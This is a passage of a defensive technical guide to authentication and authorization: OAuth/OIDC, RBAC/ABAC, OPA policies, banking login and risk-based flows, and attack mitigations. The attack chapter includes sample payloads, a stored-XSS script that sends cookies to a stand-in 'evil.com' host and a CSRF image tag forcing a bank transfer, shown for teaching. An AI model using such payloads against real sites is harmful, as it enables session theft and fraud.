│  Authorization Code      │  Web/Mobile apps with    │  High ✓  │
│  + PKCE                  │  user interaction        │          │
├──────────────────────────┼──────────────────────────┼──────────┤
│  Client Credentials      │  Service-to-service     │  High ✓  │
│                          │  (no user involved)      │          │
├──────────────────────────┼──────────────────────────┼──────────┤
│  Refresh Token           │  Extending sessions      │  High ✓  │
├──────────────────────────┼──────────────────────────┼──────────┤
│  Implicit                │  DEPRECATED              │  Low ✗   │
│  (token in URL)          │  Don't use               │          │
├──────────────────────────┼──────────────────────────┼──────────┤
│  Password                │  LEGACY ONLY             │  Medium  │
│  (Resource Owner)        │  Avoid if possible       │          │
└─────────────────────────────────────────────────────────────────┘

Client Credentials Flow (Machine-to-Machine):
─────────────────────────────────────────────────────────────────

  Service A                    Auth Server                 Service B
     │                             │                           │
     │  POST /token                │                           │
     │  grant_type=client_credentials                          │
     │  client_id=service-a        │                           │
     │  client_secret=xxx          │                           │
     │  scope=read:users           │                           │
     │────────────────────────────►│                           │
     │                             │                           │
     │  Access Token               │                           │
     │◄────────────────────────────│                           │
     │                             │                           │
     │  API Request (Bearer token) │                           │
     │─────────────────────────────────────────────────────────►
     │                             │                           │
     │  Response                   │                           │
     │◄─────────────────────────────────────────────────────────
```

### OpenID Connect

```
OpenID Connect (OIDC):
─────────────────────────────────────────────────────────────────

OIDC = OAuth2 + Identity Layer

OAuth2: Authorization (access to resources)
OIDC: Authentication (who is the user)

Key addition: ID Token
┌─────────────────────────────────────────────────────────────────┐
│  ID Token (JWT):                                                 │
│  {                                                               │
│    "iss": "https://auth.company.com",                           │
│    "sub": "user-12345",              // User identifier         │
│    "aud": "client-app-id",           // Your app                │
│    "exp": 1704067200,                                           │
│    "iat": 1704063600,                                           │
│    "auth_time": 1704063590,          // When user authenticated │
│    "nonce": "random-nonce",          // Replay protection       │
│    "name": "John Doe",               // Profile claims          │
│    "email": "john@example.com",                                 │
│    "email_verified": true,                                       │
│    "picture": "https://..."                                      │
│  }                                                               │
└─────────────────────────────────────────────────────────────────┘

OIDC Scopes:
• openid - Required, returns ID token
• profile - name, picture, etc.
• email - email, email_verified
• address - postal address
• phone - phone_number

UserInfo Endpoint:
GET /userinfo
Authorization: Bearer {access_token}

Response:
{
  "sub": "user-12345",
  "name": "John Doe",
  "email": "john@example.com"
}
```

---

![Sequence diagram: the app sends the user to the authorisation server with a PKCE code challenge; the user logs in and consents; the server redirects back with a one-time code; the app exchanges the code plus the code verifier for tokens; the app calls the API with the access token](/diagrams/security/oauth-code-pkce.svg)

## Chapter 5: Authorization Models

### RBAC (Role-Based Access Control)

```
RBAC Model:
─────────────────────────────────────────────────────────────────

Users → Roles → Permissions

┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  USERS              ROLES              PERMISSIONS              │
│  ┌─────┐           ┌─────────┐        ┌──────────────────┐     │
│  │Alice│──────────►│  Admin  │───────►│ users:create     │     │
│  └─────┘           │         │───────►│ users:read       │     │
│                    │         │───────►│ users:update     │     │
│  ┌─────┐           │         │───────►│ users:delete     │     │
│  │ Bob │───┐       └─────────┘        │ settings:manage  │     │
│  └─────┘   │                          └──────────────────┘     │
│            │       ┌─────────┐                                  │
│            └──────►│  Editor │───────►│ posts:create     │     │
│  ┌─────┐           │         │───────►│ posts:read       │     │
│  │Carol│──────────►│         │───────►│ posts:update     │     │
│  └─────┘           └─────────┘        └──────────────────┘     │
│                                                                  │
│                    ┌─────────┐        ┌──────────────────┐     │
│                    │ Viewer  │───────►│ posts:read       │     │
│                    └─────────┘        └──────────────────┘     │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Database Schema:
─────────────────────────────────────────────────────────────────

CREATE TABLE roles (
    id UUID PRIMARY KEY,
    name VARCHAR(50) UNIQUE NOT NULL,
    description TEXT
);

CREATE TABLE permissions (
    id UUID PRIMARY KEY,
    resource VARCHAR(50) NOT NULL,
    action VARCHAR(50) NOT NULL,
    UNIQUE(resource, action)
);

CREATE TABLE role_permissions (
    role_id UUID REFERENCES roles(id),
    permission_id UUID REFERENCES permissions(id),
    PRIMARY KEY (role_id, permission_id)
);

CREATE TABLE user_roles (
    user_id UUID REFERENCES users(id),
    role_id UUID REFERENCES roles(id),
    PRIMARY KEY (user_id, role_id)
);

Authorization Check:
─────────────────────────────────────────────────────────────────

func (s *AuthzService) HasPermission(userID, resource, action string) bool {
    query := `
        SELECT EXISTS (
            SELECT 1 FROM user_roles ur
            JOIN role_permissions rp ON ur.role_id = rp.role_id
            JOIN permissions p ON rp.permission_id = p.id
            WHERE ur.user_id = $1
              AND p.resource = $2
              AND p.action = $3
        )
    `
    var allowed bool
    s.db.QueryRow(query, userID, resource, action).Scan(&allowed)
    return allowed
}

// Middleware
func RequirePermission(resource, action string) gin.HandlerFunc {
    return func(c *gin.Context) {
        userID := c.GetString("user_id")
        if !authzService.HasPermission(userID, resource, action) {
            c.AbortWithStatus(403)
            return
        }
        c.Next()
    }
}

// Usage
router.DELETE("/users/:id",
    RequirePermission("users", "delete"),
    deleteUserHandler,
)
```

### ABAC (Attribute-Based Access Control)

```
ABAC Model:
─────────────────────────────────────────────────────────────────

Decisions based on attributes of:
• Subject (user attributes)
• Resource (data attributes)
• Action (operation type)
• Environment (time, location, etc.)

Example Policy:
┌─────────────────────────────────────────────────────────────────┐
│  "Allow if:                                                      │
│   - subject.department == resource.department                   │
│   - subject.clearance_level >= resource.classification          │
│   - environment.time is within business_hours                   │
│   - action is 'read'"                                           │
└─────────────────────────────────────────────────────────────────┘

ABAC Evaluation:
─────────────────────────────────────────────────────────────────

Request:
{
  "subject": {
    "id": "user-123",
    "department": "engineering",
    "clearance_level": 3,
    "roles": ["developer"]
  },
  "resource": {
    "type": "document",
    "id": "doc-456",
    "department": "engineering",
    "classification": 2
  },
  "action": "read",
  "environment": {
    "time": "2024-01-15T14:30:00Z",
    "ip_address": "10.0.1.50",
    "device_trusted": true
  }
}

Policy Engine evaluates:
• engineering == engineering ✓
• 3 >= 2 ✓
• 14:30 in business hours ✓
• action is read ✓

Result: ALLOW

ABAC vs RBAC:
─────────────────────────────────────────────────────────────────
┌────────────────────┬────────────────────┬────────────────────┐
│                    │ RBAC               │ ABAC               │
├────────────────────┼────────────────────┼────────────────────┤
│ Flexibility        │ Low                │ High               │
│ Complexity         │ Low                │ High               │
│ Fine-grained       │ No                 │ Yes                │
│ Context-aware      │ No                 │ Yes                │
│ Maintenance        │ Easy               │ Complex            │
│ Performance        │ Fast               │ Slower             │
└────────────────────┴────────────────────┴────────────────────┘

Use RBAC when: Simple role hierarchy, few permission types
Use ABAC when: Complex rules, context-dependent access
```

### Policy Engines (OPA)

```
Open Policy Agent (OPA):
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                     ARCHITECTURE                                 │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  Service                         OPA                            │
│  ┌────────────┐                 ┌────────────────────────┐     │
│  │            │  Authorization  │                        │     │
│  │  API       │  Request        │  Policy Engine         │     │
│  │  Server    │────────────────►│                        │     │
│  │            │                 │  ┌──────────────────┐  │     │
│  │            │                 │  │ Rego Policies    │  │     │
│  │            │  Allow/Deny     │  │                  │  │     │
│  │            │◄────────────────│  │ package authz    │  │     │
│  └────────────┘                 │  │ default allow =  │  │     │
│                                 │  │   false          │  │     │
│                                 │  │                  │  │     │
│                                 │  │ allow {          │  │     │
│                                 │  │   # rules        │  │     │
│                                 │  │ }                │  │     │
│                                 │  └──────────────────┘  │     │
│                                 └────────────────────────┘     │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Rego Policy Example:
─────────────────────────────────────────────────────────────────

package authz

default allow = false

# Allow admins to do anything
allow {
    input.user.roles[_] == "admin"
}

# Allow users to read their own data
allow {
    input.action == "read"
    input.resource.owner == input.user.id
}

# Allow managers to read team data
allow {
    input.action == "read"
    input.resource.team == input.user.team
    input.user.roles[_] == "manager"
}

# Time-based access
allow {
    input.action == "write"
    is_business_hours
}

is_business_hours {
    time.now_ns() > time.parse_rfc3339_ns(business_hours_start)
    time.now_ns() < time.parse_rfc3339_ns(business_hours_end)
}

API Integration:
─────────────────────────────────────────────────────────────────

// Go client for OPA
func (c *OPAClient) IsAllowed(ctx context.Context, input AuthzInput) (bool, error) {
    resp, err := c.client.Post(
        "http://opa:8181/v1/data/authz/allow",
        "application/json",
        bytes.NewBuffer(toJSON(map[string]interface{}{"input": input})),
    )

    var result struct {
        Result bool `json:"result"`
    }
    json.NewDecoder(resp.Body).Decode(&result)
    return result.Result, nil
}

// Middleware
func OPAMiddleware(opaClient *OPAClient) gin.HandlerFunc {
    return func(c *gin.Context) {
        input := AuthzInput{
            User:     extractUser(c),
            Resource: extractResource(c),
            Action:   c.Request.Method,
        }

        allowed, _ := opaClient.IsAllowed(c, input)
        if !allowed {
            c.AbortWithStatus(403)
            return
        }
        c.Next()
    }
}
```

---

## Chapter 6: Real-World Fintech Architecture

### Banking Login Flow

```
Complete Banking Authentication Flow:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────────────┐
│                        BANKING LOGIN ARCHITECTURE                        │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                          │
│  User                Mobile App             Backend Services            │
│   │                     │                         │                     │
│   │  1. Open app        │                         │                     │
│   │────────────────────►│                         │                     │
│   │                     │                         │                     │
│   │                     │  2. Get device attestation                    │
│   │                     │  (Android SafetyNet / iOS DeviceCheck)        │
│   │                     │                         │                     │
│   │  3. Biometric/MPIN  │                         │                     │
│   │────────────────────►│                         │                     │
│   │                     │                         │                     │
│   │                     │  4. POST /auth/login    │                     │
│   │                     │  {                      │                     │
│   │                     │    device_attestation,  │                     │
│   │                     │    device_id,           │                     │
│   │                     │    biometric_signature, │                     │
│   │                     │    mpin_challenge_resp  │                     │
│   │                     │  }                      │                     │
│   │                     │─────────────────────────►                     │
│   │                     │                         │                     │
│   │                     │         ┌───────────────┴───────────────┐    │
│   │                     │         │      AUTH SERVICE             │    │
│   │                     │         │                               │    │
│   │                     │         │  5. Validate device           │    │
│   │                     │         │     attestation               │    │
│   │                     │         │                               │    │
│   │                     │         │  6. Verify device binding     │    │
│   │                     │         │     (device_id → user)        │    │
│   │                     │         │                               │    │
│   │                     │         │  7. Verify biometric/MPIN     │    │
│   │                     │         │     signature                 │    │
│   │                     │         │                               │    │
│   │                     │         │  8. Check fraud signals       │    │
│   │                     │         │     - Device reputation       │    │
│   │                     │         │     - Location anomaly        │    │
│   │                     │         │     - Behavioral analysis     │    │
│   │                     │         │                               │    │
│   │                     │         │  9. Risk score: LOW/MED/HIGH │    │
│   │                     │         └───────────────┬───────────────┘    │
│   │                     │                         │                     │
│   │                     │                         │                     │
│   │                     │                    ┌────┴────┐               │
│   │                     │                    │         │               │
│   │                     │              LOW   │  RISK   │  HIGH        │
│   │                     │                    │  SCORE  │               │
│   │                     │                    └────┬────┘               │
│   │                     │                         │                     │
│   │                     │         ┌───────────────┼───────────────┐    │
│   │                     │         │               │               │    │
│   │                     │         ▼               ▼               ▼    │
│   │                     │    ┌────────┐     ┌────────┐     ┌────────┐ │
│   │                     │    │ ALLOW  │     │STEP-UP │     │ BLOCK  │ │
│   │                     │    │        │     │  AUTH  │     │        │ │
│   │                     │    └───┬────┘     └───┬────┘     └───┬────┘ │
│   │                     │        │              │              │      │
│   │                     │        │         SMS OTP        Fraud Team  │
│   │                     │        │         Required       Review      │
│   │                     │        │              │              │      │
│   │                     │        ▼              ▼              ▼      │
│   │                     │   ┌─────────────────────────────────────┐  │
│   │                     │   │         ISSUE TOKENS               │  │
│   │                     │   │  • Access Token (15 min)           │  │
│   │                     │   │  • Refresh Token (session-bound)   │  │
│   │                     │   │  • Session ID (for audit)          │  │
│   │                     │   └─────────────────────────────────────┘  │
│   │                     │                         │                   │
│   │                     │  10. Tokens             │                   │
│   │                     │◄────────────────────────│                   │
│   │                     │                         │                   │
│   │  11. Dashboard      │                         │                   │
│   │◄────────────────────│                         │                   │
│   │                     │                         │                   │
│   │                     │  12. GET /accounts      │                   │
│   │                     │  Authorization: Bearer  │                   │
│   │                     │  {access_token}         │                   │
│   │                     │─────────────────────────►                   │
│   │                     │                         │                   │
│   │                     │         ┌───────────────┴───────────────┐  │
│   │                     │         │      API GATEWAY              │  │
│   │                     │         │  • Validate JWT               │  │
│   │                     │         │  • Check token not revoked    │  │
│   │                     │         │  • Rate limiting              │  │
│   │                     │         │  • Route to service           │  │
│   │                     │         └───────────────┬───────────────┘  │
│   │                     │                         │                   │
│   │                     │  13. Account Data       │                   │
│   │                     │◄────────────────────────│                   │
│   │                     │                         │                   │
│   │  14. Display        │                         │                   │
│   │◄────────────────────│                         │                   │
│                                                                        │
└────────────────────────────────────────────────────────────────────────┘
```

### Step-Up Authentication

```
Step-Up Authentication for Sensitive Operations:
─────────────────────────────────────────────────────────────────

Normal auth sufficient for:
• View balance
• View transaction history
• Profile settings

Step-up required for:
• Add new beneficiary
• Transfer > ₹50,000
• Change MPIN
• Update mobile number

┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  User Action: "Transfer ₹1,00,000 to new beneficiary"          │
│                                │                                 │
│                                ▼                                 │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  STEP-UP DECISION ENGINE                                 │    │
│  │                                                          │    │
│  │  Evaluate:                                               │    │
│  │  • Transaction amount: ₹1,00,000 (> threshold)          │    │
│  │  • Beneficiary: NEW (not in safe list)                  │    │
│  │  • Time since last auth: 10 minutes                     │    │
│  │  • Current auth level: MPIN (level 1)                   │    │
│  │                                                          │    │
│  │  Decision: REQUIRE STEP-UP (level 2)                    │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                │                                 │
│                                ▼                                 │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  STEP-UP OPTIONS (based on user profile):               │    │
│  │                                                          │    │
│  │  • SMS OTP (always available)                           │    │
│  │  • Email OTP (if email verified)                        │    │
│  │  • Authenticator App (if enrolled)                      │    │
│  │  • Biometric (if on registered device)                  │    │
│  │  • Hardware Token (for corporate accounts)              │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                │                                 │
│                                ▼                                 │
│  User completes step-up → Transaction proceeds                  │
│                                │                                 │
│                                ▼                                 │
│  Session upgraded: auth_level = 2, step_up_time = now()        │
│  (Valid for 5 minutes for subsequent high-value operations)    │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### Risk-Based Authentication

```
Risk-Based Authentication (RBA):
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                     RISK SCORING ENGINE                          │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  INPUT SIGNALS:                                                  │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │                                                          │    │
│  │  DEVICE SIGNALS (Weight: 30%)                           │    │
│  │  • Known device? (+0 if yes, +30 if new)                │    │
│  │  • Device attestation valid? (-10 if valid)             │    │
│  │  • Rooted/jailbroken? (+50 if yes)                      │    │
│  │  • Emulator detected? (+80 if yes)                      │    │
│  │                                                          │    │
│  │  BEHAVIORAL SIGNALS (Weight: 25%)                       │    │
│  │  • Login time unusual? (+15 if 3AM)                     │    │
│  │  • Typing pattern matches? (-10 if matches)             │    │
│  │  • Transaction velocity normal? (+20 if unusual)        │    │
│  │                                                          │    │
│  │  LOCATION SIGNALS (Weight: 25%)                         │    │
│  │  • Known location? (+0 if yes, +20 if new)              │    │
│  │  • Impossible travel? (+70 if detected)                 │    │
│  │  • VPN/Proxy detected? (+30 if yes)                     │    │
│  │                                                          │    │
│  │  ACCOUNT SIGNALS (Weight: 20%)                          │    │
│  │  • Recent password change? (+15 if yes)                 │    │
│  │  • Failed login attempts? (+5 per attempt)              │    │
│  │  • Account age? (-5 if > 1 year)                        │    │
│  │                                                          │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                                                  │
│  RISK CALCULATION:                                               │
│  ─────────────────────────────────────────────────────────────  │
│  base_score = 0                                                  │
│  score += device_risk * 0.30                                    │
│  score += behavioral_risk * 0.25                                │
│  score += location_risk * 0.25                                  │
│  score += account_risk * 0.20                                   │
│                                                                  │
│  DECISION THRESHOLDS:                                            │
│  ─────────────────────────────────────────────────────────────  │
│  Score 0-30:   LOW RISK    → Allow with standard auth          │
│  Score 31-60:  MEDIUM RISK → Require 2FA                        │
│  Score 61-80:  HIGH RISK   → Require step-up + SMS             │
│  Score 81-100: CRITICAL    → Block + manual review              │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

---

## Chapter 7: Security Risks & Attack Vectors

### Common Attacks and Mitigations

```
Attack Vectors and Defenses:
─────────────────────────────────────────────────────────────────

1. REPLAY ATTACK
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Capture and resend valid authentication request        │
│                                                                  │
│  Attacker captures: POST /login {token: "valid_otp"}            │
│  Attacker replays: Same request 5 minutes later                │
│                                                                  │
│  Mitigations:                                                    │
│  • Nonce in every request (single-use)                         │
│  • Timestamp validation (reject if > 5 min old)                │
│  • TOTP has 30-second window                                   │
│  • Mark OTP as used after first verification                   │
│                                                                  │
│  Implementation:                                                 │
│  request_id = uuid.New()                                        │
│  redis.SetEX(request_id, "used", 5*time.Minute)                │
│  // On verify: check if request_id already exists              │
└─────────────────────────────────────────────────────────────────┘

2. CSRF (Cross-Site Request Forgery)
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Trick authenticated user into making unwanted request  │
│                                                                  │
│  Victim visits: attacker.com                                    │
│  Page contains: <img src="https://bank.com/transfer?to=attacker&amount=1000">│
│  Browser sends: Request with victim's cookies                   │
│                                                                  │
│  Mitigations:                                                    │
│  • CSRF tokens (unique per session/request)                    │
│  • SameSite cookie attribute                                    │
│  • Check Origin/Referer headers                                │
│  • Re-authentication for sensitive actions                      │
│                                                                  │
│  Implementation:                                                 │
│  // Generate CSRF token                                         │
│  csrfToken := generateSecureRandom(32)                         │
│  session.Set("csrf_token", csrfToken)                          │
│                                                                  │
│  // In form: <input type="hidden" name="csrf" value="...">     │
│                                                                  │
│  // Validate on POST                                            │
│  if request.FormValue("csrf") != session.Get("csrf_token") {   │
│      return 403, "Invalid CSRF token"                          │
│  }                                                              │
└─────────────────────────────────────────────────────────────────┘

3. XSS (Cross-Site Scripting)
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Inject malicious script that steals tokens             │
│                                                                  │
│  Stored XSS:                                                     │
│  Comment field: <script>fetch('evil.com?cookie='+document.cookie)</script>│
│  Every user viewing comment → token stolen                      │
│                                                                  │
│  Impact on auth:                                                 │
│  • Steal access tokens from localStorage                        │
│  • Steal session cookies (if not HttpOnly)                      │
│  • Perform actions as victim                                    │
│                                                                  │
│  Mitigations:                                                    │
│  • HttpOnly cookies (JS can't read)                             │
│  • Content-Security-Policy headers                              │
│  • Input sanitization and output encoding                       │
│  • Don't store tokens in localStorage                           │
│                                                                  │
│  Cookie flags:                                                   │
│  Set-Cookie: session=abc123;                                    │
│    HttpOnly;          // JS can't access                        │
│    Secure;            // HTTPS only                             │
│    SameSite=Strict;   // Not sent cross-origin                 │
│    Path=/;                                                      │
│    Max-Age=3600                                                 │
└─────────────────────────────────────────────────────────────────┘

4. TOKEN THEFT
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Steal JWT from network or storage                      │
│                                                                  │
│  Vectors:                                                        │
│  • Man-in-the-middle (HTTP instead of HTTPS)                   │
│  • XSS stealing from localStorage                               │
│  • Malware on device                                            │
│  • Log files containing tokens                                  │
│                                                                  │
│  Mitigations:                                                    │
│  • HTTPS everywhere (HSTS)                                      │
│  • Short token expiry (15 minutes)                              │
│  • Refresh token rotation                                       │
│  • Token binding to device/IP                                   │
│  • Don't log tokens                                             │
│                                                                  │
│  Token binding implementation:                                   │
│  // Include device fingerprint in token                         │
│  claims["device_fp"] = deviceFingerprint                        │
│                                                                  │
│  // Validate on every request                                   │
│  if token.DeviceFingerprint != currentDeviceFingerprint {      │
│      return 401, "Token bound to different device"             │
│  }                                                              │
└─────────────────────────────────────────────────────────────────┘

5. CREDENTIAL STUFFING
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Use leaked credentials from other breaches             │
│                                                                  │
│  Attacker has: List of email/password from LinkedIn breach      │
│  Attacker tries: Same credentials on your banking app           │
│  Success rate: 0.5-2% (people reuse passwords)                  │
│                                                                  │
│  Mitigations:                                                    │
│  • Check against HaveIBeenPwned API                             │
│  • Require 2FA                                                   │
│  • Rate limiting (per IP, per account)                          │
│  • CAPTCHA after failures                                        │
│  • Detect distributed attacks (same password, many accounts)   │
│  • Account lockout with notification                            │
│                                                                  │
│  Implementation:                                                 │
│  // Check password against breached list                        │
│  sha1Hash := sha1.Sum([]byte(password))                         │
│  prefix := hex.EncodeToString(sha1Hash[:])[:5]                 │
│  resp, _ := http.Get("https://api.pwnedpasswords.com/range/" + prefix)│
│  // Check if full hash in response                              │
└─────────────────────────────────────────────────────────────────┘

6. PHISHING
┌─────────────────────────────────────────────────────────────────┐
│  Attack: Fake login page captures real credentials              │
│                                                                  │
│  User receives: "Your account is locked. Login here:"          │
│  Link goes to: hdfc-bank-secure.com (fake)                     │
│  User enters: Real username and password                        │
│                                                                  │
│  Mitigations:                                                    │
│  • FIDO2/WebAuthn (phishing-resistant)                         │
│  • Domain binding (keys work only on real domain)              │
│  • User education                                               │
│  • Email authentication (DMARC, DKIM, SPF)                     │
│  • In-app login only (no email links to login)                 │
│                                                                  │
│  Why WebAuthn is phishing-resistant:                            │
│  • Credential bound to specific origin (domain)                │
│  • Fake site can't trigger real site's credential              │
│  • Even if user clicks phishing link, key won't work           │
└─────────────────────────────────────────────────────────────────┘
```

---

## Chapter 8: Advanced Topics

### Zero Trust Architecture

```
Zero Trust Principles:
─────────────────────────────────────────────────────────────────

"Never trust, always verify"

Traditional (Perimeter-based):
┌─────────────────────────────────────────────────────────────────┐
│  Outside firewall = untrusted                                   │
│  Inside firewall = trusted ← WRONG ASSUMPTION                  │
│                                                                  │
│  Problem: Once attacker is inside, free movement                │
└─────────────────────────────────────────────────────────────────┘

Zero Trust:
┌─────────────────────────────────────────────────────────────────┐
│  Every request is verified, regardless of location              │
│                                                                  │
│  Principles:                                                     │
│  1. Verify explicitly                                           │
│     - Always authenticate and authorize                         │
│     - Use all available data points (identity, location,        │
│       device, data classification)                              │
│                                                                  │
│  2. Use least privilege access                                  │
│     - Just-in-time access                                       │
│     - Just-enough access                                        │
│     - Risk-based adaptive policies                              │
│                                                                  │
│  3. Assume breach                                                │
│     - Minimize blast radius                                     │
│     - Segment access                                            │
│     - Verify end-to-end encryption                             │
│     - Use analytics for threat detection                        │
└─────────────────────────────────────────────────────────────────┘

Zero Trust Architecture:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  User/Device          Policy Engine           Resources         │
│  ┌─────────┐         ┌─────────────┐         ┌─────────┐       │
│  │         │         │  • Identity  │         │  API 1  │       │
│  │ Request │────────►│  • Device    │────────►│  API 2  │       │
│  │ + Context│        │  • Behavior  │ Allow/  │  API 3  │       │
│  │         │         │  • Data      │ Deny    │  Data   │       │
│  └─────────┘         └─────────────┘         └─────────┘       │
│       │                     │                       │           │
│       │                     │                       │           │
│       └─────────────────────┼───────────────────────┘           │
│                             │                                    │
│                     All traffic encrypted (mTLS)                │
│                     Continuous verification                     │
│                     No implicit trust                           │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### mTLS (Mutual TLS)

```
Mutual TLS for Service-to-Service Auth:
─────────────────────────────────────────────────────────────────

Standard TLS:
• Client verifies server certificate
• Server doesn't verify client (anonymous)

Mutual TLS:
• Client verifies server certificate
• Server verifies client certificate
• Both parties authenticated

┌─────────────────────────────────────────────────────────────────┐
│                        mTLS HANDSHAKE                            │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  Service A                                    Service B         │
│  (Client)                                     (Server)          │
│     │                                             │             │
│     │  1. ClientHello                             │             │
│     │────────────────────────────────────────────►│             │
│     │                                             │             │
│     │  2. ServerHello                             │             │
│     │     + Server Certificate                    │             │
│     │     + CertificateRequest                    │             │
│     │◄────────────────────────────────────────────│             │
│     │                                             │             │
│     │  3. Verify server cert                      │             │
│     │     against trusted CA                      │             │
│     │                                             │             │
│     │  4. Client Certificate                      │             │
│     │     + CertificateVerify (signature)         │             │
│     │────────────────────────────────────────────►│             │
│     │                                             │             │
│     │                              5. Verify client│             │
│     │                                 cert against │             │
│     │                                 trusted CA   │             │
│     │                                             │             │
│     │  6. Encrypted communication                 │             │
│     │◄───────────────────────────────────────────►│             │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Service Mesh (Istio/Linkerd):
• Automatic mTLS between services
• Certificate rotation
• No application code changes
```

### Secure Key Storage (HSM)

```
Hardware Security Module (HSM):
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  Application Server                   HSM                       │
│  ┌────────────────────┐              ┌────────────────────┐    │
│  │                    │              │  TAMPER-RESISTANT  │    │
│  │  Private keys?     │              │  HARDWARE          │    │
│  │  NO!               │              │                    │    │
│  │                    │              │  ┌──────────────┐  │    │
│  │  Only key handles  │  Request     │  │ Private Keys │  │    │
│  │  ───────────────── │  Sign(data)  │  │ (never leave)│  │    │
│  │                    │─────────────►│  └──────────────┘  │    │
│  │                    │              │                    │    │
│  │                    │  Signature   │  Crypto operations │    │
│  │                    │◄─────────────│  happen inside HSM │    │
│  │                    │              │                    │    │
│  └────────────────────┘              └────────────────────┘    │
│                                                                  │
│  Key never leaves HSM                                           │
│  Even if server compromised, key is safe                        │
│  Tamper detection destroys keys if physical attack              │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Cloud HSM Options:
• AWS CloudHSM
• Azure Dedicated HSM
• Google Cloud HSM
• HashiCorp Vault (software HSM)

Use Cases:
• JWT signing keys
• Database encryption keys
• Payment card processing (PCI-DSS)
• Certificate authority keys
```

---

## Chapter 9: Authentication Methods Comparison

```
┌─────────────────┬────────────┬──────────┬───────────┬─────────────────────┐
│ Method          │ Security   │ UX       │ Revocable │ Best Use Case       │
├─────────────────┼────────────┼──────────┼───────────┼─────────────────────┤
│ Password        │ Low-Medium │ Familiar │ Yes ✓     │ Basic apps, with 2FA│
│ SMS OTP         │ Medium     │ Good     │ Yes ✓     │ 2FA fallback        │
│ TOTP            │ High       │ Good     │ Yes ✓     │ Primary 2FA         │
│ MPIN            │ Medium     │ Excellent│ Yes ✓     │ Banking apps        │
│ Biometric       │ High       │ Excellent│ No ✗      │ Device unlock, 2FA  │
│ Hardware Token  │ Very High  │ Poor     │ Yes ✓     │ High-security       │
│ WebAuthn/FIDO2  │ Very High  │ Excellent│ Yes ✓     │ Phishing-resistant  │
│ mTLS            │ Very High  │ N/A      │ Yes ✓     │ Service-to-service  │
└─────────────────┴────────────┴──────────┴───────────┴─────────────────────┘
```

---

## Chapter 10: Production Best Practices

### Security Checklist

```
Authentication Security Checklist:
─────────────────────────────────────────────────────────────────

SECRETS MANAGEMENT:
□ Never hardcode secrets in code
□ Use environment variables or secret managers
□ Rotate keys regularly (90 days max)
□ Use different keys per environment

TOKEN SECURITY:
□ Short access token expiry (15-30 minutes)
□ Secure refresh token storage (HttpOnly cookie)
□ Implement refresh token rotation
□ Device binding for sensitive apps

PASSWORD SECURITY:
□ Use Argon2id or bcrypt (cost 12+)
□ Enforce minimum 12 characters
□ Check against breached password lists
□ No password hints or security questions

SESSION MANAGEMENT:
□ Regenerate session ID after login
□ Implement absolute session timeout
□ Destroy session on logout (client AND server)
□ Single session per user (optional)

MONITORING:
□ Log all authentication events
□ Alert on anomalous patterns
□ Track failed login attempts
□ Monitor for credential stuffing

RATE LIMITING:
□ Per-IP rate limiting
□ Per-account rate limiting
□ Exponential backoff on failures
□ CAPTCHA after threshold
```

### Audit Logging

```go
type AuthEvent struct {
    Timestamp     time.Time         `json:"timestamp"`
    EventType     string            `json:"event_type"`
    UserID        string            `json:"user_id,omitempty"`
    Email         string            `json:"email,omitempty"`
    IPAddress     string            `json:"ip_address"`
    UserAgent     string            `json:"user_agent"`
    DeviceID      string            `json:"device_id,omitempty"`
    SessionID     string            `json:"session_id,omitempty"`
    Success       bool              `json:"success"`
    FailureReason string            `json:"failure_reason,omitempty"`
    RiskScore     int               `json:"risk_score,omitempty"`
    MFAMethod     string            `json:"mfa_method,omitempty"`
    GeoLocation   *GeoLocation      `json:"geo_location,omitempty"`
    Metadata      map[string]string `json:"metadata,omitempty"`
}

// Event types:
// login_attempt, login_success, login_failure
// logout, session_expired, session_revoked
// mfa_challenge, mfa_success, mfa_failure
// password_change, password_reset_request
// account_locked, account_unlocked
// suspicious_activity

func LogAuthEvent(event AuthEvent) {
    // Send to SIEM (Splunk, ELK, etc.)
    // Required for compliance (PCI-DSS, SOC2)
    authLogger.Info("auth_event",
        zap.String("event_type", event.EventType),
        zap.String("user_id", event.UserID),
        zap.String("ip", event.IPAddress),
        zap.Bool("success", event.Success),
        zap.Int("risk_score", event.RiskScore),
    )
}
```

---

## Conclusion

Authentication and authorization are not single features they're layered security systems. The strongest architectures:

1. **Use multiple factors** - Something you know, have, and are
2. **Verify continuously** - Not just at login, but throughout the session
3. **Assume breach** - Design for when (not if) credentials are stolen
4. **Log everything** - Detection is as important as prevention
5. **Keep it usable** - Security that users bypass is no security at all

The goal is defense in depth: if one layer fails, others protect the system. Build your auth system like you're protecting a bank because in many cases, you are.
